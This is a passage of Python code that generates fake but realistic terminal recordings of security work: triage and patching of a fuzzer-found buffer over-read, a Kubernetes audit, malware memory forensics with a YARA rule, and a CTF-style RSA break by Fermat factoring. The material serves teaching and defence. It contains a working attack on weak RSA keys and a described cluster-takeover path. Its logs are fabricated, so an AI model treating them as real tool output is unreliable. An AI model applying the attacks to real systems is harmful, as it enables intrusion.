    bad = r + size
    text = 0x55 << 40 | R.randrange(1 << 28) << 12
    pc = [text + x for x in (0x11c5b2, 0x11cd0e, 0x11d244, 0x11b9a1, 0x3f0c4, 0x3f7a9, 0x40e95, 0x41b72, 0x2d1fe, 0x5a4c6)]
    sp = 0x7ffc << 32 | R.randrange(1 << 28) << 4
    sh.out("=" * 65)
    red = lambda s_: c("1;31", s_)
    sh.out(red(f"=={pid}==ERROR: AddressSanitizer: heap-buffer-overflow on address {bad:#x} at pc {pc[0]:#x} bp {sp:#x} sp {sp - 8:#x}"))
    sh.out(c("1;34", f"READ of size 1 at {bad:#x} thread T0"))
    sh.wait(.8, 1.3)
    fr = [f"in {lib}_read_len {root}/src/{lib}.c:{ln}:16", f"in {lib}_parse_node {root}/src/{lib}.c:{ln + 58}:9",
          f"in {lib}_parse {root}/src/{lib}.c:{ln + 103}:12", f"in LLVMFuzzerTestOneInput {root}/fuzz/fuzz_{lib}.c:15:9"]
    fr += [f"in fuzzer::{f} ({root}/fuzz_{lib}+{p - text:#x})" for f, p in zip((
        "Fuzzer::ExecuteCallback(unsigned char const*, unsigned long)", "Fuzzer::RunOne(unsigned char const*, unsigned long, bool, fuzzer::InputInfo*, bool, bool*)",
        "Fuzzer::MutateAndTestOne()", "Fuzzer::Loop(std::vector<fuzzer::SizedFile, std::allocator<fuzzer::SizedFile>>&)",
        "FuzzerDriver(int*, char***, int (*)(unsigned char const*, unsigned long))"), pc[4:])]
    for i, f in enumerate(fr):
        sh.out(f"    #{i} {pc[i]:#x} {f}")
    sh.out(f"\n{c('1;32', f'{bad:#x} is located 0 bytes after {size}-byte region [{r:#x},{bad:#x})')}")
    sh.out(c("1;35", "allocated by thread T0 here:"))
    sh.out(f"    #0 {text + 0xda3f3:#x} in malloc ({root}/fuzz_{lib}+0xda3f3)\n    #1 {pc[3] - 0x5c:#x} in LLVMFuzzerTestOneInput {root}/fuzz/fuzz_{lib}.c:9:20")
    sh.out(f"\nSUMMARY: AddressSanitizer: heap-buffer-overflow {root}/src/{lib}.c:{ln}:16 in {lib}_read_len")
    sh.out("Shadow bytes around the buggy address:")
    shadow = {(r >> 3) + k: (0 if (k + 1) * 8 <= size else size - k * 8) for k in range((size + 7) // 8)}
    row = bad & ~127
    for k in range(-3, 4):
        base, cells = row + k * 128, ""
        for g in range(16):
            v = shadow.get((base >> 3) + g)
            hit = base + g * 8 == bad & ~7
            tag = f"{v:02x}" if v is not None else "fa"
            cells += f"[{tag}]" if hit else ("" if cells.endswith("]") else " ") + tag
        sh.out(f"{'=>' if k == 0 else '  '}{base:#x}:{cells}")
    sh.lines("""
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07 
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  Stack after return:      f5
  Global redzone:          f9
  ASan internal:           fe""")
    sh.out(f"=={pid}==ABORTING")
    sh.out(f"MS: 3 ChangeByte-EraseBytes-ChangeBinInt-; base unit: {hx(40)}")
    sh.out(",".join(f"0x{x:x}" for x in data) + ",")
    sh.out(f"artifact_prefix='./'; Test unit written to ./{crash}")
    sh.cmd(f"xxd cr«{crash[2:]}»", (5, 12))
    hexd(sh, data)
    sh.cmd(f"sed -n '{ln - 11},{ln + 6}p' src/{lib}.c", (3, 7))
    sh.lines(f"""
/* DER style length: short form below 0x80, else 0x80 | count */
static int {lib}_read_len(struct {lib}_buf *b, size_t *out)
{{
    size_t len, i, n;

    if (b->pos >= b->size)
        return -1;
    len = b->data[b->pos++];
    if (len & 0x80) {{
        n = len & 0x7f;
        for (len = 0, i = 0; i < n; i++)
            len = len << 8 | b->data[b->pos++];
    }}
    if (len > b->size - b->pos)
        return -1;
    *out = len;
    return 0;
}}""")
    sh.cmd("# n is never checked against what is left. also n > sizeof(len) shifts bits out", (7, 15))
    sh.cmd(f"cat > /tmp/len.patch <<'EOF'", (4, 8))
    patch = f"""--- a/src/{lib}.c
+++ b/src/{lib}.c
@@ -{ln - 3},4 +{ln - 3},6 @@ static int {lib}_read_len(struct {lib}_buf *b, size_t *out)
     if (len & 0x80) {{
         n = len & 0x7f;
+        if (n > sizeof(len) || n > b->size - b->pos)
+            return -1;
         for (len = 0, i = 0; i < n; i++)
             len = len << 8 | b->data[b->pos++];"""
    for l in patch.split("\n") + ["EOF"]:
        sh.t.write("> ")
        sh.wait(.1, .5)
        sh.type(l, typos=False)
        sh.out()
    sh.cmd("git apply --check /tmp/len.patch && git apply /tmp/len.patch && git diff --stat", (2, 5))
    sh.out(f" src/{lib}.c | 2 {c('32', '++')}\n 1 file changed, 2 insertions(+)")
    sh.cmd(f"«{build}» && ./fuzz_{lib} {crash}", (2, 4))
    sh.wait(2.5, 4)
    sh.out(f"INFO: Running with entropic power schedule (0xFF, 100).\nINFO: Seed: {R.randrange(1 << 32)}")
    sh.out(f"./fuzz_{lib}: Running 1 inputs 1 time(s) each.\nRunning: {crash}\nExecuted {crash} in 0 ms\n***\n*** NOTE: fuzzing was not performed, you have only\n***       executed the target code on a fixed set of inputs.\n***")
    sh.cmd(f"mv {crash[:7]}«{crash[7:]}» tests/regress/len-overread.bin && ./fuzz_{lib} -max_total_time=60 corpus/", (4, 8))
    fuzz_run(sh, cov, R.randint(48, 60), 61, done=True)
    sh.cmd(f"git add -A src tests && git commit -m '{lib}: bound the long-form length count'", (4, 8))
    sh.wait(.1, .3)
    sh.out(f"[main {hx(7)}] {lib}: bound the long-form length count\n 2 files changed, 2 insertions(+)\n create mode 100644 tests/regress/len-overread.bin")
    sh.notes([f"over-read in {lib}_read_len, long form count not bounded. up to 127 bytes",
              "read only, no write. leak possible if the caller echoes the value back",
              "fixed + regression input. mail upstream before pushing the branch"])


def fuzz_run(sh, cov, files, secs, done=False):
    base = 0x55 << 40 | R.randrange(1 << 28) << 12
    ncnt = 412
    big, tot = R.randint(600, 900), R.randint(7000, 9900)
    corp, rss = files - R.randint(3, 8), 32
    ft = cov * 2 + R.randint(20, 60)
    sh.wait(.2, .4)
    sh.lines(f"""
INFO: Running with entropic power schedule (0xFF, 100).
INFO: Seed: {R.randrange(1 << 32)}
INFO: Loaded 1 modules   ({ncnt} inline 8-bit counters): {ncnt} [{base:#x}, {base + ncnt:#x}), 
INFO: Loaded 1 PC tables ({ncnt} PCs): {ncnt} [{base + ncnt + 4:#x},{base + ncnt + 4 + ncnt * 16:#x}), 
INFO: {files:>8} files found in corpus/
INFO: -max_len is not provided; libFuzzer will not generate inputs larger than 4096 bytes
INFO: seed corpus: files: {files} min: 4b max: {big}b total: {tot}b rss: {rss}Mb""")
    sh.out(f"#{files + 1}\tINITED cov: {cov} ft: {ft} corp: {corp}/{tot - 900}b exec/s: 0 rss: {rss}Mb")
    t0, n, tot, pulse = sh.t.t, files + 1, tot - 900, 1024
    rate = R.randint(30000, 52000)
    muts = ["ChangeBit", "InsertByte", "CrossOver", "EraseBytes", "ShuffleBytes", "ChangeByte", "CopyPart",
            "ChangeBinInt", "InsertRepeatedBytes", "ChangeASCIIInt", "CMP"]
    gap = .02
    while sh.t.t - t0 < secs:
        sh.wait(gap, gap * 2.4)
        gap = min(gap * R.uniform(1.0, 1.28), 7)
        el = sh.t.t - t0
        n = max(n + 3, int(el * rate))
        while pulse < n:
            pulse *= 2
            if pulse >= n and pulse // 2 > 60000:
                sh.out(f"#{pulse // 2}\tpulse  cov: {cov} ft: {ft} corp: {corp}/{tot}b lim: {big} exec/s: {int(pulse // 2 / max(1, int(el)))} rss: {rss}Mb")
        n = max(n, pulse // 2 + 1)
        L = R.randint(6, big)
        m = R.sample(muts, R.randint(1, 5))
        rss = min(480, rss + R.randint(0, 9))
        new = R.random() < .62
        if new:
            ft += R.randint(1, 4)
            cov += R.random() < .45
            corp += 1
            tot += L
        else:
            tot -= R.randint(1, 9)
        kind = "NEW   " if new else "REDUCE"
        sh.out(f"#{n}\t{kind} cov: {cov} ft: {ft} corp: {corp}/{tot}b lim: {big} exec/s: {int(n / int(el)) if el >= 1 else 0} rss: {rss}Mb L: {L}/{big} MS: {len(m)} {'-'.join(m)}-")
    if done:
        el = int(sh.t.t - t0)
        n = int(el * rate)
        sh.out(f"#{n}\tDONE   cov: {cov} ft: {ft} corp: {corp}/{tot}b lim: {big} exec/s: {n // el} rss: {rss}Mb\nDone {n} runs in {el} second(s)")
    return cov


def hexd(sh, data, base=0):
    for i in range(0, len(data), 16):
        b = data[i:i + 16]
        h = " ".join(b[k:k + 2].hex() for k in range(0, len(b), 2))
        sh.out(f"{base + i:08x}: {h:<39}  " + "".join(chr(x) if 32 <= x < 127 else "." for x in b), .02)


# -- campaign 6: read-only audit of a Kubernetes cluster --------------------
def cluster(sh, w):
    ctx = f"{w.org}-{R.choice(['prod', 'staging', 'eu1'])}"
    ver = f"v1.{R.randint(31, 33)}.{R.randint(1, 8)}"
    rs = lambda: "".join(R.choice("bcdfghjklmnpqrstvwxz2456789") for _ in range(9))
    sf = lambda: "".join(R.choice("bcdfghjklmnpqrstvwxz2456789") for _ in range(5))
    nodes = [f"{ctx}-cp-1"] + [f"{ctx}-worker-{i}" for i in range(1, 4)]
    days = R.randint(90, 400)
    sh.start_notes(f"# {ctx} - cluster review, read-only account")
    sh.cd("mkdir -p audit/" + ctx + " && cd $_", "~/audit/" + ctx)
    sh.cmd("kubectl config use-context " + ctx[:4] + f"«{ctx[4:]}»")
    sh.out(f'Switched to context "{ctx}".')
    sh.cmd("kubectl auth whoami")
    sh.wait(.3, .7)
    sh.lines(f"ATTRIBUTE   VALUE\nUsername    audit-readonly\nGroups      [auditors system:authenticated]")
    sh.cmd("kubectl get nodes -o wide", (2, 5))
    sh.wait(.3, .7)
    W = max(map(len, nodes)) + 3
    sh.out(f"{'NAME':<{W}}STATUS   ROLES           AGE    VERSION   INTERNAL-IP      OS-IMAGE                         KERNEL-VERSION   CONTAINER-RUNTIME")
    for i, n in enumerate(nodes):
        sh.out(f"{n:<{W}}Ready    {'control-plane' if i == 0 else '<none>':<16}{str(days) + 'd':<7}{ver:<10}{w.net + '.' + str(60 + i):<17}Debian GNU/Linux 12 (bookworm)   6.1.0-28-amd64   containerd://1.7.24")
    sh.cmd("kubectl get pods -A", (2, 5))
    sh.wait(.4, .9)
    pods = [("ingress-nginx", f"ingress-nginx-controller-{rs()}-{sf()}", 1), ("kube-system", f"coredns-{rs()}-{sf()}", 1),
            ("kube-system", f"coredns-{rs()}-{sf()}", 1), ("kube-system", f"etcd-{nodes[0]}", 1),
            ("kube-system", f"kube-apiserver-{nodes[0]}", 1), ("kube-system", f"kube-controller-manager-{nodes[0]}", 1),
            ("kube-system", f"kube-scheduler-{nodes[0]}", 1)]
    pods += [("kube-system", f"kube-proxy-{sf()}", 1) for _ in nodes]
    runner = f"build-runner-{rs()}-{sf()}"
    pods += [("monitoring", "prometheus-main-0", 2), ("monitoring", f"grafana-{rs()}-{sf()}", 1),
             ("ops", runner, 1), ("ops", f"backup-agent-{sf()}", 1), ("ops", f"backup-agent-{sf()}", 1), ("ops", f"backup-agent-{sf()}", 1),
             ("shop", f"api-{rs()}-{sf()}", 1), ("shop", f"api-{rs()}-{sf()}", 1), ("shop", f"frontend-{rs()}-{sf()}", 1),
             ("shop", "postgres-0", 1), ("shop", f"worker-{rs()}-{sf()}", 1)]
    P = max(len(p[1]) for p in pods) + 3
    sh.out(f"{'NAMESPACE':<16}{'NAME':<{P}}READY   STATUS    RESTARTS   AGE")
    for ns, p, k in pods:
        sh.out(f"{ns:<16}{p:<{P}}{k}/{k}     Running   {R.choice([0, 0, 0, 1, 3]):<11}{R.randint(2, 60)}d")
    sh.cmd("kubectl get pods -A -o json | jq -r '.items[] | select(any(.spec.containers[]; .securityContext.privileged==true)) | [.metadata.namespace, .metadata.name] | @tsv'", (6, 13))
    sh.wait(.6, 1.2)
    sh.out("\n".join(f"{ns}\t{p}" for ns, p, _ in pods if "kube-proxy" in p or p == runner))
    sh.cmd("# kube-proxy is normal. the runner is not", (3, 7))
    sh.cmd(f"kubectl -n ops get pod build-«{runner[6:]}» -o yaml | sed -n '/^spec:/,/^status:/p' | head -44", (3, 6))
    sh.wait(.3, .7)
    sh.lines(f"""
spec:
  containers:
  - env:
    - name: RUNNER_URL
      value: https://git.{w.dom}/
    - name: RUNNER_TOKEN
      valueFrom:
        secretKeyRef:
          key: token
          name: runner-registration
    image: registry.{w.dom}/ops/build-runner:latest
    imagePullPolicy: Always
    name: runner
    resources: {{}}
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /var/run/containerd/containerd.sock
      name: containerd
    - mountPath: /var/run/secrets/kubernetes.io/serviceaccount
      name: kube-api-access-{sf()}
      readOnly: true
  nodeName: {nodes[2]}
  restartPolicy: Always
  serviceAccount: build-runner
  serviceAccountName: build-runner
  volumes:
  - hostPath:
      path: /run/containerd/containerd.sock
      type: Socket
    name: containerd""")
    sh.cmd("# privileged, host socket, latest tag. what can its service account do", (6, 12))
    sh.cmd("kubectl get clusterrolebindings -o json | jq -r '.items[] | select(.roleRef.name==\"cluster-admin\") | .metadata.name as $n | .subjects[]? | [$n, .kind, .namespace // \"-\", .name] | @tsv' | column -t", (3, 7))
    sh.wait(.5, 1)
    sh.lines(f"""
cluster-admin         Group           -            system:masters
helm-tmp-debug        ServiceAccount  ops          build-runner
kubeadm:cluster-admins  Group         -            kubeadm:cluster-admins""".replace("cluster-admin         Group           -            system", "cluster-admin           Group           -    system").replace("helm-tmp-debug        ServiceAccount  ops          ", "helm-tmp-debug          ServiceAccount  ops  ").replace("Group         -            kubeadm", "Group           -    kubeadm"))
    sh.cmd("kubectl get clusterrolebinding helm-tmp-debug -o jsonpath='{.metadata.creationTimestamp}{\"\\n\"}'", (3, 7))
    sh.wait(.3, .6)
    sh.out(time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(sh.t.t - (days - 12) * 86400 - R.randint(0, 40000))))
    sh.echo_note(f"HIGH ops/build-runner: privileged + containerd socket + cluster-admin. anyone who can push a pipeline owns the cluster")
    sh.cmd("kubectl get networkpolicies -A", (2, 5))
    sh.wait(.3, .6)
    sh.out("No resources found")
    sh.cmd("kubectl get ns --show-labels", (2, 5))
    sh.wait(.3, .6)
    sh.out(f"{'NAME':<18}STATUS   AGE    LABELS")
    for ns in ("default", "ingress-nginx", "kube-node-lease", "kube-public", "kube-system", "monitoring", "ops", "shop"):
        lab = f"kubernetes.io/metadata.name={ns}" + (",pod-security.kubernetes.io/enforce=baseline" if ns == "shop" else "")
        sh.out(f"{ns:<18}Active   {str(days) + 'd':<7}{lab}")
    sh.echo_note("MED no network policies at all. pod security only enforced in shop")
    sh.cmd("kubectl -n shop get deploy api -o json | jq '.spec.template.spec.containers[].env'", (3, 7))
    sh.wait(.3, .7)
    v = lambda s_: c("32", f'"{s_}"')
    k = lambda s_: c("34;1", f'"{s_}"') + ": "
    env = [("DB_HOST", "postgres"), ("DB_USER", "shop"), ("DB_PASSWORD", w.db_pw), ("LOG_LEVEL", "info")]
    sh.out("[\n" + ",\n".join("  {\n    " + k("name") + v(a) + ",\n    " + k("value") + v(b) + "\n  }" for a, b in env) + "\n]")
    sh.cmd("# password in plain env", (2, 5))
    img = f"registry.{w.dom}/shop/api:{R.randint(1, 4)}.{R.randint(0, 20)}.{R.randint(0, 9)}"
    sh.cmd(f"trivy image --severity HIGH,CRITICAL --ignore-unfixed {img}", (3, 6))
    ts = lambda: time.strftime("%Y-%m-%dT%H:%M:%S%z", time.localtime(sh.t.t))
    inf = lambda m: sh.out(f"{ts()}\t{c('34', 'INFO')}\t{m}", .5)
    inf("[vuln] Vulnerability scanning is enabled")
    inf("[secret] Secret scanning is enabled")
    inf("[secret] If your scanning is slow, please try '--scanners vuln' to disable secret scanning")
    sh.wait(7, 14)
    inf('Detected OS\tfamily="debian" version="12.5"')
    inf(f'[debian] Detecting vulnerabilities...\tos_version="12" pkg_num={R.randint(88, 140)}')
    inf("Number of language-specific files\tnum=1")
    inf("[python-pkg] Detecting vulnerabilities...")
    # real, public advisories
    osv = [("libexpat1", "CVE-2024-45491", "CRITICAL", "2.5.0-1", "2.5.0-1+deb12u1", "libexpat: Integer Overflow or Wraparound"),
           ("libexpat1", "CVE-2024-45492", "CRITICAL", "2.5.0-1", "2.5.0-1+deb12u1", "libexpat: integer overflow"),
           ("libssl3", "CVE-2024-6119", "HIGH", "3.0.11-1~deb12u2", "3.0.14-1~deb12u2", "openssl: possible DoS in X.509 name checks")]
    py = [("gunicorn", "CVE-2024-1135", "HIGH", "21.2.0", "22.0.0", "gunicorn: HTTP request smuggling"),
          ("Werkzeug", "CVE-2024-34069", "HIGH", "3.0.1", "3.0.3", "werkzeug: code execution via debugger")]
    for title, rows in ((f"{img} (debian 12.5)", osv), ("Python (python-pkg)", py)):
        crit = sum(x[2] == "CRITICAL" for x in rows)
        sh.out(f"\n{title}\n{'=' * len(title)}\nTotal: {len(rows)} (HIGH: {len(rows) - crit}, CRITICAL: {crit})\n")
        head = ("Library", "Vulnerability", "Severity", "Installed Version", "Fixed Version", "Title")
        wd = [max(len(str(x[i])) for x in rows + [head]) for i in range(6)]
        bar = lambda a, b, d: a + b.join("─" * (x + 2) for x in wd) + d
        sh.out(bar("┌", "┬", "┐"))
        sh.out("│" + "│".join(f" {h:^{x}} " for h, x in zip(head, wd)) + "│")
        for x in rows:
            sh.out(bar("├", "┼", "┤"))
            cells = [f" {str(q):<{z}} " for q, z in zip(x, wd)]
            cells[2] = c("31" if x[2] == "CRITICAL" else "91", cells[2])
            sh.out("│" + "│".join(cells) + "│")
        sh.out(bar("└", "┴", "┘"))
    sh.notes(["MED db password as plain env in shop/api, visible to every auditor (hi)",
              f"MED {img.split('/', 1)[1]}: 5 fixable high/critical, base image is old",
              "helm-tmp-debug binding is as old as the cluster. remove first, ask later"])
    sh.show_notes()


# -- campaign 7: reading a memory image -------------------------------------
def memory(sh, w):
    pc = f"WS-{R.randint(100, 499)}"
    img = f"{pc.lower()}.raw"
    user = w.users[3]
    dat = R.choice(["qx", "tm", "vh"]) + str(R.randint(10, 99)) + ".dat"
    ip = f"{w.net}.{R.randint(100, 250)}"
    c2 = R.choice(["203.0.113.", "198.51.100."]) + str(R.randint(4, 250))
    boot = sh.t.t - 2 * 86400 - R.randint(0, 20000)
    z = lambda off: time.strftime("%Y-%m-%d %H:%M:%S.000000 UTC", time.gmtime(boot + off))
    pids = [4] + sorted(R.sample(range(100, 2400), 9)) + R.sample(range(2600, 9900), 7)
    pids = [p // 4 * 4 or 4 for p in pids]
    names = ["System", "Registry", "smss.exe", "csrss.exe", "wininit.exe", "services.exe", "lsass.exe", "svchost.exe",
             "svchost.exe", "winlogon.exe", "explorer.exe", "OUTLOOK.EXE", "WINWORD.EXE", "rundll32.exe", "msedge.exe", "OneDrive.exe", "conhost.exe"]
    parent = [None, 0, 0, 2, 2, 4, 4, 5, 5, 2, 9, 10, 11, 12, 10, 10, 13]
    rd = pids[13]
    off = [0, 1, 2, 6, 7, 7, 8, 9, 9, 8, 95, 340, 5120, 5134, 410, 120, 5134]
    prog = lambda: sh.out("\rProgress:  100.00\t\tPDB scanning finished                        ")
    sh.start_notes(f"# {pc} memory image, user {user}")
    sh.cd(f"cd cases/{w.org}/mem«ory»", f"~/cases/{w.org}/memory")
    sh.cmd(f"sha256sum -c {img}.sha256")
    sh.wait(9, 16)
    sh.out(f"{img}: OK")

    def vol(cmd, think=(2, 6), lo=4, hi=9):
        sh.cmd(cmd, think)
        sh.wait(.8, 1.4)
        sh.out("Volatility 3 Framework 2.11.0")
        t_end = sh.t.t + R.uniform(lo, hi)
        p = 0
        while sh.t.t < t_end:
            p = min(99, p + R.uniform(2, 14))
            sh.out(f"\rProgress: {p:7.2f}\t\tScanning memory_layer using BytesScanner", end="")
            sh.wait(.3, .7)
        prog()

    vol(f"vol -f {img} windows.info", (1, 3), 6, 12)
    ker = 0xf80000000000 | R.randrange(1 << 20) << 21
    sh.out("\nVariable\tValue\n")
    sh.lines(f"""
Kernel Base\t0x{ker:x}
DTB\t0x1ad000
Is64Bit\tTrue
IsPAE\tFalse
layer_name\t0 WindowsIntel32e
memory_layer\t1 FileLayer
Major/Minor\t15.19041
MachineType\t34404
KeNumberProcessors\t4
SystemTime\t{time.strftime('%Y-%m-%d %H:%M:%S+00:00', time.gmtime(boot + 6300))}
NtSystemRoot\tC:\\Windows
NtProductType\tNtProductWinNt
NtMajorVersion\t10
NtMinorVersion\t0""")
    vol(f"vol -f {img} windows.pslist | cut -f1-3,5,6,9", (2, 5))
    sh.out("\nPID\tPPID\tImageFileName\tThreads\tHandles\tCreateTime\n")
    for i, n in enumerate(names):
        pp = 0 if parent[i] is None else pids[parent[i]]
        sh.out(f"{pids[i]}\t{pp}\t{n:<14}\t{R.randint(2, 90)}\t-\t{z(off[i])}", .05)
    sh.cmd("# word starting rundll32, there we go", (5, 10))
    vol(f"vol -f {img} windows.cmdline --pid {pids[11]} {pids[12]} {rd}", (2, 4))
    doc = R.choice(["Invoice", "Remittance", "Overdue"]) + f"_{R.randint(10000, 99999)}.docm"
    sh.out("\nPID\tProcess\tArgs\n")
    sh.out(f"{pids[11]}\tOUTLOOK.EXE\t\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\" ", .1)
    sh.out(f"{pids[12]}\tWINWORD.EXE\t\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n \"C:\\Users\\{user}\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\{hx(8).upper()}\\{doc}\"", .1)
    sh.out(f"{rd}\trundll32.exe\trundll32.exe C:\\Users\\{user}\\AppData\\Local\\Temp\\{dat},Start")
    vol(f"vol -f {img} windows.netscan | grep -E 'Proto|{rd}|{pids[12]}'", (3, 7), 8, 15)
    va = lambda: f"0x{0xbe0000000000 | R.randrange(1 << 36) << 4:x}"
    sh.out("Offset\tProto\tLocalAddr\tLocalPort\tForeignAddr\tForeignPort\tState\tPID\tOwner\tCreated")
    for st, d in (("CLOSED", 5150), ("CLOSED", 5450), ("ESTABLISHED", 6240)):
        sh.out(f"{va()}\tTCPv4\t{ip}\t{R.randint(49700, 65000)}\t{c2}\t443\t{st}\t{rd}\trundll32.exe\t{z(d)}")
    vol(f"vol -f {img} windows.malfind --pid {rd}", (3, 6), 5, 10)
    reg = R.randrange(1 << 20) << 16 | 0x1a0 << 32
    sh.out("\nPID\tProcess\tStart VPN\tEnd VPN\tTag\tProtection\tCommitCharge\tPrivateMemory\tFile output\tNotes\tHexdump\tDisasm\n")
    sh.out(f"{rd}\trundll32.exe\t{reg:#x}\t{reg + 0x3bfff:#x}\tVadS\tPAGE_EXECUTE_READWRITE\t60\t1\tDisabled\tMZ header")
    hdr = bytes.fromhex("4d5a90000300000004000000ffff0000b8000000000000004000000000000000") + bytes(28) + b"\xf8\0\0\0"
    for i in range(0, 64, 8):
        b = hdr[i:i + 8]
        sh.out(" ".join(f"{x:02x}" for x in b) + "\t" + "".join(chr(x) if 32 <= x < 127 else "." for x in b))
    sh.lines("\n" + "\n".join(f"{reg + o:#x}:\t{i}" for o, i in ((0, "pop\tr10"), (2, "nop"), (3, "add\tbyte ptr [rbx], al"), (5, "add\tbyte ptr [rax], al"), (7, "add\tbyte ptr [rax + rax], al"))))
    sh.cmd("# rwx, private, whole PE in there. dump it", (4, 8))
    vol(f"vol -f {img} -o out windows.vadinfo --pid {rd} --address {reg:#x} --dump | tail -1 | cut -f1-3,11", (3, 6))
    dmp = f"pid.{rd}.vad.{reg:#x}-{reg + 0x3bfff:#x}.dmp"
    sh.out(f"{rd}\trundll32.exe\t{va()}\t{dmp}")
    sh.cmd(f"cd out && sha256sum *.dmp && file *.dmp", (2, 4))
    sh.cwd += "/out"
    sh.out(f"{hx(64)}  {dmp}\n{dmp}: PE32+ executable for MS Windows 6.00 (DLL), x86-64, 6 sections")
    sh.cmd("strings -el *.dmp | sort -u | grep -vE '^.{0,5}$' | head -14", (3, 6))
    sh.lines(f"%APPDATA%\\\\{dat[:4]}\\\\state.bin\n%COMPUTERNAME%|%USERNAME%|%USERDOMAIN%\n/api/v2/ping\n/api/v2/task\nContent-Type: application/octet-stream\nGlobal\\\\{{{hx(8)}-{hx(4)}-{hx(4)}-{hx(4)}-{hx(12)}}}\nMozilla/5.0 (Windows NT 10.0; Win64; x64)\nSOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\n{c2}".replace("\\\\", "\\"))
    sh.cmd("cat > ../loader.yar", (6, 12))
    for l in ("rule loader_%s {" % dat[:4], "  strings:", '    $a = "/api/v2/task" wide', '    $b = "%COMPUTERNAME%|%USERNAME%|%USERDOMAIN%" wide',
              "  condition:", "    uint16(0) == 0x5a4d and all of them", "}"):
        sh.wait(.2, 1)
        sh.type(l)
        sh.out()
    sh.wait(.4, .9)
    sh.cmd("yara -s ../loader.yar .", (1, 3))
    sh.wait(.1, .3)
    a = R.randint(0x20000, 0x28000) & ~7
    sh.out(f"loader_{dat[:4]} ./{dmp}")
    for tag, o, s_ in (("$a", a, "/api/v2/task"), ("$b", a + 0x140, "%COMPUTERNAME%|%USERNAME%|%USERDOMAIN%")):
        sh.out(f"{o:#x}:{tag}: " + "\\x00".join(s_) + "\\x00")
    sh.cd("cd ..", f"~/cases/{w.org}/memory")
    sh.notes([f"mail -> {doc} -> WINWORD ({pids[12]}) -> rundll32 ({rd}) {dat},Start",
              f"loader in rwx region {reg:#x}, talks to {c2}:443",
              "likely Run key + state.bin on disk, check the disk image tomorrow",
              "yara rule works on the dump. run it over the other images first"])
    sh.show_notes()


# -- campaign 8: crypto puzzles; the numbers and the maths are real ---------
def is_prime(n):
    if any(n % p == 0 for p in (3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37)):
        return False
    d, s = n - 1, 0
    while d % 2 == 0:
        d, s = d // 2, s + 1
    for _ in range(12):
        x = pow(R.randrange(2, n - 1), d, n)
        if x in (1, n - 1):
            continue
        for _ in range(s - 1):
            x = x * x % n
            if x == n - 1:
                break
        else:
            return False
    return True


def next_prime(n):
    n |= 1
    while not is_prime(n):
        n += 2
    return n


def puzzles(sh, w):
    e = 65537
    p = next_prime(R.getrandbits(512) | 3 << 510)
    q = next_prime(p + (R.getrandbits(262) | 1 << 262))
    n = p * q
    flag = "flag{" + R.choice(["close_primes_are_close_friends", "fermat_would_be_proud", "keep_your_primes_apart", "fermat_did_it_by_hand"]) + "_" + hx(6) + "}"
    ct = pow(int.from_bytes(flag.encode(), "big"), e, n)
    P = c("1;35", ">>> ")
    D = c("1;35", "... ")

    def py(line, res=None, think=(1.5, 5), pr=P):
        sh.t.write(pr)
        sh.wait(*think)
        sh.type(line, typos=False)
        sh.out()
        if res is not None:
            sh.wait(.05, .2)
            sh.out(res)

    def repl():
        sh.cmd("python3", (2, 5))
        sh.wait(.1, .3)
        sh.out('Python 3.14.2 (main, Dec  5 2025, 00:00:00) [GCC 15.2.1 20251111 (Red Hat 15.2.1-4)] on linux\nType "help", "copyright", "credits" or "license" for more information.')

    readme = "Our intern sped up key generation. Both primes share their upper half now."
    sh.start_notes("# crypto warmups")
    sh.cd("cd ctf/cry«pto»/twins", "~/ctf/crypto/twins")
    day = time.strftime("%b %e %H:%M", time.localtime(sh.t.t - 7000))
    pub = 272
    sh.cmd("ls -l")
    sh.out(f"total 12\n-rw-r--r--. 1 {sh.user} {sh.user} {len(readme) + 1:>3} {day} README\n-rw-r--r--. 1 {sh.user} {sh.user} 128 {day} flag.enc\n-rw-r--r--. 1 {sh.user} {sh.user} {pub} {day} pub.pem")
    sh.cmd("cat README", (1, 2))
    sh.out(readme)
    sh.cmd("openssl rsa -pubin -in pub.pem -noout -text", (2, 4))
    sh.wait(.05, .1)
    sh.out("Public-Key: (1024 bit)\nModulus:")
    raw = b"\0" + n.to_bytes(128, "big")
    for i in range(0, len(raw), 15):
        sh.out("    " + ":".join(f"{x:02x}" for x in raw[i:i + 15]) + (":" if i + 15 < len(raw) else ""))
    sh.out("Exponent: 65537 (0x10001)")
    sh.cmd("# shared upper half, so p and q are close. fermat", (6, 14))
    repl()
    py("from math import isqrt")
    py("import subprocess", think=(1, 3))
    py("out = subprocess.check_output('openssl rsa -pubin -in pub.pem -noout -modulus', shell=True)")
    py("n = int(out.split(b'=')[1], 16)")
    py("n.bit_length()", str(n.bit_length()))
    py("a = isqrt(n) + 1")
    py("steps = 0")
    py("while isqrt(a*a - n)**2 != a*a - n:", think=(3, 7))
    py("    a += 1; steps += 1", pr=D, think=(.3, 1))
    py("", pr=D, think=(.3, .8))
    a, steps = isqrt(n) + 1, 0
    while isqrt(a * a - n) ** 2 != a * a - n:
        a, steps = a + 1, steps + 1
    b = isqrt(a * a - n)
    py("steps", str(steps), (.8, 2))
    py("b = isqrt(a*a - n)")
    py("p, q = a - b, a + b")
    py("p * q == n", "True")
    py("hex(q - p)", repr(hex(2 * b)))
    py("p", str(a - b))
    py("d = pow(65537, -1, (p-1)*(q-1))", think=(2, 5))
    py("c = int.from_bytes(open('flag.enc', 'rb').read(), 'big')")
    py("m = pow(c, d, n)")
    m = pow(ct, pow(e, -1, (a - b - 1) * (a + b - 1)), n)
    py("m.to_bytes(128, 'big').lstrip(b'\\0')", repr(m.to_bytes(128, "big").lstrip(b"\0")))
    py("exit", think=(3, 7))
    sh.echo_note("twins: fermat factoring, " + str(steps) + " steps", "../notes.md")

    # repeating-key xor, solved from a known header
    key = R.choice([b"lantern", b"compass", b"harbour", b"sparrow", b"granite"])
    flag2 = "flag{" + R.choice(["headers_give_it_away", "xor_is_not_a_cipher", "known_plaintext_wins"]) + "_" + hx(6) + "}"
